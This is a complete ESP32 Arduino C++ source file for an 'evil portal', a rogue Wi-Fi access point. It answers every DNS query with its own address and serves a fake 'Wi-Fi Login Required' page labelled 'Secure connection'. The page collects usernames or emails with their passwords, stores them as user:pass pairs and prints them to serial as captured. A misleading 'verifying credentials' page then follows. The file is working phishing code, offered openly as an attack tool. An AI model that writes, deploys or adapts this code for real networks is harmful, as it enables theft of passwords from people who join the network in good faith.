#include "evil_portal.h"
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>

#define EP_MAX_CAPTURES 10
#define EP_AP_IP IPAddress(192, 168, 4, 1)
#define EP_AP_GATEWAY IPAddress(192, 168, 4, 1)
#define EP_AP_SUBNET IPAddress(255, 255, 255, 0)

static WebServer  sServer(80);
static DNSServer  sDNS;
static bool       sRunning = false;
static String     sCaptures[EP_MAX_CAPTURES];
static int        sCaptureCount = 0;
static uint32_t   sRequestCount = 0;
static uint32_t   sConnectCount = 0;
static String     sLastIP = "";

// Embedded HTML page — minimal captive portal login form
static const char EP_HTML[] PROGMEM = R"HTML(
<!DOCTYPE html><html><head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Network Login</title>
<style>
body{font-family:Arial;margin:0;background:#f2f2f2}
.card{max-width:340px;margin:60px auto;padding:24px;background:#fff;border-radius:10px;box-shadow:0 2px 8px rgba(0,0,0,.15)}
h2{color:#2c3e50;margin:0 0 8px}
p{color:#666;font-size:14px;margin:0 0 20px}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #ccc;border-radius:6px;font-size:15px;box-sizing:border-box}
button{width:100%;padding:12px;background:#3498db;color:#fff;border:none;border-radius:6px;font-size:16px;cursor:pointer;margin-top:12px}
button:hover{background:#2980b9}
.footer{text-align:center;color:#aaa;font-size:11px;margin-top:20px}
</style></head><body>
<div class="card">
<h2>Wi-Fi Login Required</h2>
<p>Please sign in to access the internet.</p>
<form action="/login" method="POST">
<input type="text" name="user" placeholder="Email or username" required>
<input type="password" name="pass" placeholder="Password" required>
<button type="submit">Connect</button>
</form>
<div class="footer">Secure connection</div>
</div></body></html>
)HTML";

static const char EP_THANKS[] PROGMEM = R"HTML(
<!DOCTYPE html><html><head><meta charset="UTF-8"><title>Connecting...</title>
<style>body{font-family:Arial;text-align:center;padding:60px;background:#f2f2f2}
h2{color:#27ae60}</style></head>
<body><h2>Connecting...</h2><p>Please wait while we verify your credentials.</p>
<script>setTimeout(function(){window.location.href='/'},3000);</script>
</body></html>
)HTML";

void evilPortalInit() {
  sServer.on("/", HTTP_GET, []() {
    sRequestCount++;
    sServer.send_P(200, "text/html", EP_HTML);
  });

  sServer.on("/login", HTTP_POST, []() {
    sRequestCount++;
    String user = sServer.arg("user");
    String pass = sServer.arg("pass");
    if (user.length() > 0 && pass.length() > 0) {
      if (sCaptureCount < EP_MAX_CAPTURES) {
        sCaptures[sCaptureCount] = user + ":" + pass;
        sCaptureCount++;
        Serial.printf("[EP] CAPTURED: %s:%s\n", user.c_str(), pass.c_str());
      } else {
        Serial.println("[EP] Capture buffer full");
      }
    }
    sServer.send_P(200, "text/html", EP_THANKS);
  });

  // Catch-all for captive portal detection
  sServer.onNotFound([]() {
    sRequestCount++;
    sServer.sendHeader("Location", String("http://") + EP_AP_IP.toString() + "/", true);
    sServer.send(302, "text/plain", "");
  });
}

bool evilPortalStart(const String& ssid, const String& password) {
  if (sRunning) return true;

  WiFi.persistent(false);
  WiFi.mode(WIFI_AP);
  WiFi.softAPConfig(EP_AP_IP, EP_AP_GATEWAY, EP_AP_SUBNET);

  bool ok;
  if (password.length() >= 8) {
    ok = WiFi.softAP(ssid.c_str(), password.c_str());
  } else {
    ok = WiFi.softAP(ssid.c_str());  // open network
  }

  if (!ok) return false;

  // Start DNS server — answer all queries with our IP (captive portal behavior)
  sDNS.start(53, "*", EP_AP_IP);

  // Re-init handlers (in case Stop cleared them)
  evilPortalInit();
  sServer.begin();

  sRunning = true;
  sRequestCount = 0;
  sConnectCount = 0;
  sLastIP = WiFi.softAPIP().toString();
  Serial.printf("[EP] Started AP '%s' at %s\n", ssid.c_str(), sLastIP.c_str());
  return true;
}

void evilPortalStop() {
  if (!sRunning) return;
  sServer.stop();
  sDNS.stop();
  WiFi.softAPdisconnect(true);
  sRunning = false;
  Serial.println("[EP] Stopped");
}

bool evilPortalIsRunning() { return sRunning; }

void evilPortalPoll() {
  if (!sRunning) return;
  sDNS.processNextRequest();
  sServer.handleClient();
  sConnectCount = WiFi.softAPgetStationNum();
}

int evilPortalCaptureCount() { return sCaptureCount; }

String evilPortalGetCapture(int idx) {
  if (idx < 0 || idx >= sCaptureCount) return "";
  return sCaptures[idx];
}

void evilPortalClearCaptures() { sCaptureCount = 0; }

uint32_t evilPortalGetRequestCount() { return sRequestCount; }
uint32_t evilPortalGetConnectCount() { return sConnectCount; }
String evilPortalGetIP() { return sLastIP; }
int evilPortalGetClientCount() { return WiFi.softAPgetStationNum(); }